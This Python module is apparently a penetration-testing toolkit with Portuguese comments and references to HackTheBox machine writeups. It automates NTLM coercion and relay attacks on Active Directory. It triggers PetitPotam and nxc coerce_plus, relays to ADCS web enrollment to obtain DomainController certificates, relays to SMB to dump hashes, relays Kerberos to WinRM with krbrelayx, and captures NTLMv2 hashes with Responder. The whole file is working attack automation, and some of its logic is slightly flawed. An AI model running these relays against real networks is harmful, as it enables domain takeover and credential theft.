"""
NTLM Coercion + Relay module.
Técnicas: PetitPotam → ntlmrelayx para ADCS (ESC8) ou SMB.
Referência: darkzero.htb, eighteen.htb, nanocorp.htb writeups.
OPSEC: --remove-mic necessário quando MIC está presente na negociação.
"""
import subprocess
import signal
import os
import time
from pathlib import Path
from rich.console import Console

console = Console()


def _run_bg(cmd: list[str]) -> subprocess.Popen:
    console.print(f"[dim]$ {' '.join(cmd)} &[/dim]")
    return subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE)


def _run(cmd: list[str], dry_run: bool = False) -> tuple[int, str, str]:
    console.print(f"[dim]$ {' '.join(cmd)}[/dim]")
    if dry_run:
        return 0, "<dry-run>", ""
    r = subprocess.run(cmd, capture_output=True, text=True, timeout=30)
    return r.returncode, r.stdout, r.stderr


def ntlm_relay_to_adcs(attacker_ip: str, adcs_ip: str, adcs_host: str,
                        loot_dir: Path, dry_run: bool = False) -> subprocess.Popen | None:
    """
    Inicia ntlmrelayx apontando para ADCS HTTP endpoint (ESC8).
    Fica em background aguardando coerção.
    Ref: pirate.htb — relay para /certsrv/certfnsh.asp
    """
    console.print(f"\n[red][*] Iniciando ntlmrelayx → ADCS {adcs_host}[/red]")
    console.print("[yellow][!] Manter rodando e acionar PetitPotam em seguida.[/yellow]")
    out = loot_dir / "adcs" / "relay"
    out.mkdir(parents=True, exist_ok=True)

    target = f"http://{adcs_ip}/certsrv/certfnsh.asp"
    cmd = [
        "impacket-ntlmrelayx",
        "-smb2support",
        "--remove-mic",                 # bypass MIC — crítico (nanocorp writeup)
        "-t", target,
        "--adcs",
        "--template", "DomainController",
        "-l", str(out),
    ]
    if dry_run:
        console.print(f"[dim][dry-run] {' '.join(cmd)}[/dim]")
        console.print(f"[dim]    Output → {out}[/dim]")
        return None

    proc = _run_bg(cmd)
    time.sleep(2)
    if proc.poll() is not None:
        console.print("[red][-] ntlmrelayx terminou inesperadamente.[/red]")
        return None
    console.print(f"[green][+] ntlmrelayx PID {proc.pid} aguardando coerção...[/green]")
    return proc


def ntlm_relay_to_smb(attacker_ip: str, target_ip: str,
                       loot_dir: Path, dry_run: bool = False) -> subprocess.Popen | None:
    """
    ntlmrelayx para SMB — dump SAM/hashes do alvo.
    """
    console.print(f"\n[red][*] ntlmrelayx → SMB {target_ip}[/red]")
    out = loot_dir / "relay"
    out.mkdir(parents=True, exist_ok=True)

    cmd = [
        "impacket-ntlmrelayx",
        "-smb2support",
        "--remove-mic",
        "-t", f"smb://{target_ip}",
        "-i",                           # modo interativo
        "-l", str(out),
    ]
    if dry_run:
        console.print(f"[dim][dry-run] {' '.join(cmd)}[/dim]")
        return None

    proc = _run_bg(cmd)
    time.sleep(2)
    if proc.poll() is not None:
        console.print("[red][-] ntlmrelayx (SMB) terminou inesperadamente.[/red]")
        return None
    console.print(f"[green][+] ntlmrelayx PID {proc.pid} aguardando coerção...[/green]")
    return proc


def petitpotam(attacker_ip: str, target_ip: str,
               domain: str, user: str | None, password: str | None,
               dry_run: bool = False) -> None:
    """
    PetitPotam — força autenticação NTLM do alvo para attacker_ip.
    Requer: python3 PetitPotam.py (instalado em /opt ou PATH).
    """
    console.print(f"\n[red][*] PetitPotam → forçar auth de {target_ip} para {attacker_ip}[/red]")
    console.print("[yellow][!] Event IDs: 4648 (explicit credential logon), 5145 (share access)[/yellow]")

    # Localizar PetitPotam
    import shutil
    pp_path = (shutil.which("PetitPotam.py")
               or "/home/hexnullbyte/Tools/Windows/Binaries/PetitPotam/PetitPotam.py"
               or "/opt/PetitPotam/PetitPotam.py")

    cmd = ["python3", pp_path]
    if user and password:
        cmd += ["-u", user, "-p", password, "-d", domain]
    cmd += [f"{attacker_ip}@445", target_ip]

    _run(cmd, dry_run)


def krbrelayx_to_winrm(attacker_ip: str, target_ip: str,
                        loot_dir: Path, dry_run: bool = False) -> subprocess.Popen | None:
    """
    krbrelayx — relay Kerberos para WinRM (port 5986).
    ntlmrelayx NÃO suporta WinRM — usar krbrelayx nesse caso.
    Ref: nanocorp.htb writeup — única ferramenta que funciona com WinRM relay.
    """
    console.print(f"\n[red][*] krbrelayx → WinRM {target_ip}:5986[/red]")
    console.print("[yellow][!] ntlmrelayx não suporta WinRM — krbrelayx obrigatório aqui.[/yellow]")

    import shutil
    krbrelayx = (shutil.which("krbrelayx")
                 or "/home/hexnullbyte/Tools/Repos/Git-Windows/krbrelayx/krbrelayx.py"
                 or "/opt/krbrelayx/krbrelayx.py")
    out = loot_dir / "relay"
    out.mkdir(parents=True, exist_ok=True)

    cmd = [
        "python3", krbrelayx,
        "--target", f"https://{target_ip}:5986/wsman",
        "-l", str(out),
    ]
    if dry_run:
        console.print(f"[dim][dry-run] {' '.join(cmd)}[/dim]")
        return None

    proc = _run_bg(cmd)
    time.sleep(2)
    if proc.poll() is not None:
        console.print("[red][-] krbrelayx terminou inesperadamente.[/red]")
        return None
    console.print(f"[green][+] krbrelayx PID {proc.pid} aguardando coerção WinRM...[/green]")
    return proc


def responder_start(interface: str = "tun0", dry_run: bool = False) -> subprocess.Popen | None:
    """
    Inicia Responder para captura de NTLMv2 (hash crackável offline).
    Combinar com xp_dirtree, CVE-2025-24071 ou PetitPotam.
    """
    console.print(f"\n[cyan][*] Responder em {interface} — captura NTLMv2[/cyan]")
    cmd = ["sudo", "responder", "-I", interface, "-wv"]
    if dry_run:
        console.print(f"[dim][dry-run] {' '.join(cmd)}[/dim]")
        return None
    proc = _run_bg(cmd)
    time.sleep(1)
    console.print(f"[green][+] Responder PID {proc.pid}[/green]")
    return proc


def stop_relay(proc: subprocess.Popen | None) -> None:
    if proc and proc.poll() is None:
        proc.send_signal(signal.SIGINT)
        console.print(f"[dim][*] ntlmrelayx (PID {proc.pid}) encerrado.[/dim]")


def nxc_coerce_plus(attacker_ip: str, target_ip: str,
                    domain: str, user: str, password: str | None,
                    ntlm_hash: str | None,
                    dry_run: bool = False) -> None:
    """
    nxc smb coerce_plus — enumera e aciona TODOS os vetores de coerção disponíveis.
    Inclui: PetitPotam, PrinterBug, DFSCoerce, ShadowCoerce, MSEven6.
    Ref: nanocorp.htb — coerce_plus mais abrangente que PetitPotam isolado.
    Requer: LISTENER IP para capturar autenticação no Responder/ntlmrelayx.
    """
    console.print(f"\n[red][*] nxc coerce_plus → {target_ip} | listener: {attacker_ip}[/red]")
    console.print("[yellow][!] Iniciar Responder ou ntlmrelayx ANTES.[/yellow]")

    cmd = ["nxc", "smb", target_ip]
    if password:
        cmd += ["-u", user, "-p", password, "-d", domain]
    elif ntlm_hash:
        lm, nt = ntlm_hash.split(":")[-2], ntlm_hash.split(":")[-1] if ":" in ntlm_hash else ("", ntlm_hash)
        cmd += ["-u", user, "-H", ntlm_hash, "-d", domain]
    cmd += ["-M", "coerce_plus", "-o", f"LISTENER={attacker_ip}"]

    _run(cmd, dry_run)


def parse_relay_cert(loot_dir: Path) -> Path | None:
    """Localiza o .pfx gerado pelo ntlmrelayx após relay bem-sucedido."""
    relay_dir = loot_dir / "adcs" / "relay"
    pfxs = list(relay_dir.glob("*.pfx")) if relay_dir.exists() else []
    if pfxs:
        console.print(f"[green][+] Certificado relay → {pfxs[0]}[/green]")
        return pfxs[0]
    b64s = list(relay_dir.glob("*.b64")) if relay_dir.exists() else []
    if b64s:
        console.print(f"[green][+] Certificado base64 → {b64s[0]}[/green]")
        return b64s[0]
    return None
